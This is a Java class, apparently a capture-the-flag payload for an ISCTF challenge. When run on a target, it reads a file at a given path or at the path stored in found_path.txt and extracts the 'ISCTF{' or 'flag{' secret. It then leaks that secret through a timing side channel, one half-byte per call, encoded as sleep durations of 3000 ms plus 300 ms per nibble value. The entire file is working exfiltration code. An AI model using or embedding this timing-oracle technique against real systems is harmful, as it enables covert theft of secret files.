import java.nio.file.*;
import java.nio.charset.StandardCharsets;

// 读【单个已知文件】里的 flag，按 ASCII 半字节编码回传（偶低奇高，两发一字符）
// 路径优先取 PATH 常量（非 "AUTO" 时），否则读 found_path.txt
public class ScanFile {
    static final int IDX = 0;
    static final String PATH = "AUTO";   // ← 填死路径，或保持 AUTO 读 found_path.txt

    public static void open() {
        String val = null;
        try {
            String pth = PATH.equals("AUTO")
                ? new String(Files.readAllBytes(Paths.get("found_path.txt")), StandardCharsets.UTF_8).trim()
                : PATH;
            String c = new String(Files.readAllBytes(Paths.get(pth)), StandardCharsets.UTF_8);
            int i = c.indexOf("ISCTF{");
            if (i < 0) i = c.toLowerCase().indexOf("flag{");
            if (i >= 0) {
                int e = c.indexOf('}', i);
                if (e >= 0) val = c.substring(i, e + 1);   // 完整值含 }；只要主体用 substring(i+6,e)
            }
        } catch (Throwable t) {}

        try {
            if (val == null || IDX / 2 >= val.length()) {
                Thread.sleep(9000L); return;   // 读完 / 没找到 哨兵
            }
            int ch = val.charAt(IDX / 2);
            int nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
            Thread.sleep(3000L + 300L * nib);
        } catch (Throwable t) {}
    }
}
